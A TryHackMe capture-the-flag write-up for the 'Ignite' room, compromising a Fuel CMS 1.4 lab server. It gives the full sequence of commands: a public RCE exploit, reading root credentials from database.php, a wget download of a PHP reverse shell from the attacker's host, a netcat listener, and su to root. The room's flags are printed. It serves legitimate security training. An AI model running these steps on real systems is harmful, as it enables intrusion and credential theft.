# <div align="center">Ignite - TryHackMe writeup</div>

<div align="center">A new start-up has a few issues with their web server</div>

<div align="center"> <img alt="Difficulty: Easy" src="https://img.shields.io/badge/Difficulty-Easy-brightgreen" /> <img alt="OS: Linux" src="https://img.shields.io/badge/OS-Linux-blue" /> </div>

<p align="center"><img src="images/01-room-banner.png" alt="Ignite room" /></p>

Tryhackme Room link :- https://tryhackme.com/r/room/ignite

## Let start the machine

<p align="center"><img src="images/02-target-info.png" alt="Target machine information" /></p>

## 1. Let Make a Nmap scan to list down services.

```
nmap 10.10.96.206 -sV -sC -Pn
```

<p align="center"><img src="images/03-nmap-scan.png" alt="Nmap scan" /></p>

We get HTTP service on port 80.

## Let's navigate to this website

<p align="center"><img src="images/04-fuel-cms-home.png" alt="Welcome to Fuel CMS, version 1.4" /></p>

Version of the website is already mention, As if we scroll down we get some info here.

<p align="center"><img src="images/05-fuel-cms-default-creds.png" alt="Default admin credentials on the home page" /></p>

OK so we have an admin panel for the website and it have default credentials **admin:admin**, Let get logged in .

<p align="center"><img src="images/06-fuel-login.png" alt="Fuel CMS login" /></p>

The Whole website is messed up it won't even load properly.

<p align="center"><img src="images/07-fuel-dashboard.png" alt="Fuel CMS dashboard" /></p>

As there is version given already , Let search about this if we Find any CVE or RCE or any other exploiting methods.

## Here Fuel CMS version 1.4 have present RCE.

<p align="center"><img src="images/08-exploitdb-search.png" alt="Exploit-DB search for Fuel CMS 1.4" /></p>

Let Use the [Fuel CMS 1.4.1 - Remote Code Execution (3)](https://www.exploit-db.com/exploits/50477). download the payload.

```
python3 50477.py -u http://10.10.96.206
```

<p align="center"><img src="images/09-exploit-run.png" alt="Running the exploit" /></p>

It worked I get in here.

As we read the default page of website we know the location of database.

<p align="center"><img src="images/10-fuel-db-location.png" alt="Database config location on the default page" /></p>

**Database** is located at **fuel/application/config/database.php**.

SO let use "**cat**" command to view the database:

```
cat fuel/application/config/database.php
```

<p align="center"><img src="images/11-database-config.png" alt="database.php with the root credentials" /></p>

We got root username and password but issue is how we get root shell.

## Let make a directory scan if there is any upload page or panel.

I'm using **dirsearch** you can use **gobuster** and other as you like.

```
dirsearch -u 10.10.96.206
```

<p align="center"><img src="images/12-dirsearch-start.png" alt="dirsearch starting" /></p>

As the scan is ongoing let explore more.

After running few Command I got user flag.txt

```
cat /home/www-data/flag.txt
```

<p align="center"><img src="images/13-user-flag.png" alt="Reading the user flag" /></p>

**User-flag.txt**

```
6470e394cbf6dab6a91682cc8585059b
```

As the scan is complete I don't find any upload panel to upload my reverse-shell

<p align="center"><img src="images/14-dirsearch-results.png" alt="dirsearch results" /></p>

I'm just check for suid file. But I forgot that

<p align="center"><img src="images/15-suid-check.png" alt="SUID search" /></p>

It not responding anyway

Let see if **wget** is present on this system. So we can download our own reverse shell.

<p align="center"><img src="images/16-wget-check.png" alt="wget is installed" /></p>

That pretty good.

## Let Get the shell

As wget is present let download our own reverse-shell to get root.

I'm using pentest monkey reverse shell

- https://github.com/pentestmonkey/php-reverse-shell

Let Configure it.

<p align="center"><img src="images/17-reverse-shell-folder.png" alt="php-reverse-shell folder" /></p>

Open this php reverse-shell in any text editor you like. I am using nano.

<p align="center"><img src="images/18-reverse-shell-config.png" alt="Setting IP and port in the reverse shell" /></p>

Replace IP here with your own VPN IP of Tryhackme

Now Open python server.

```
python3 -m http.server 80
```

<p align="center"><img src="images/19-python-server.png" alt="Python HTTP server" /></p>

the server is running state.

Open netcat to lister mode to catch incoming connection. I'm giving 1234 as default port of my reverse-shell pre-configured

```
nc -lnvp 1234
```

<p align="center"><img src="images/20-netcat-listener.png" alt="Netcat listener on 1234" /></p>

Now Download this reverse-shell In target system

As my reverse-shell is in my directory I need to specify the path of reverse-shell.

```
wget http://10.17.120.99/Lab/Ignite/php-reverse-shell/php-reverse-shell.php
```

<p align="center"><img src="images/21-wget-download.png" alt="Downloading the reverse shell on the target" /></p>

Let see python server

<p align="center"><img src="images/22-server-log.png" alt="Python server log" /></p>

Downloaded successfully

Let Execute our reverse-shell.

## Visit website in browser.

<p align="center"><img src="images/23-website-browser.png" alt="Website in the browser" /></p>

Add path to url for reverse-shell.

```
http://10.10.96.206/php-reverse-shell.php
```

<p align="center"><img src="images/24-reverse-shell-url.png" alt="Opening the reverse shell URL" /></p>

We got shell here.

<p align="center"><img src="images/25-shell-received.png" alt="Reverse shell received" /></p>

We Know the root password Let logged in as ROOT.

<p align="center"><img src="images/26-su-fail.png" alt="su needs a terminal" /></p>

Let make this shell stable.

```
python -c 'import pty; pty.spawn("/bin/bash")'
```

<p align="center"><img src="images/27-shell-stable.png" alt="Stable shell, su root" /></p>

We got root.

<p align="center"><img src="images/28-root-flag.png" alt="Root flag" /></p>

**Root-flag.txt**

```
b9bbcb33e11b80be759c4e844862482d
```

Thanks You
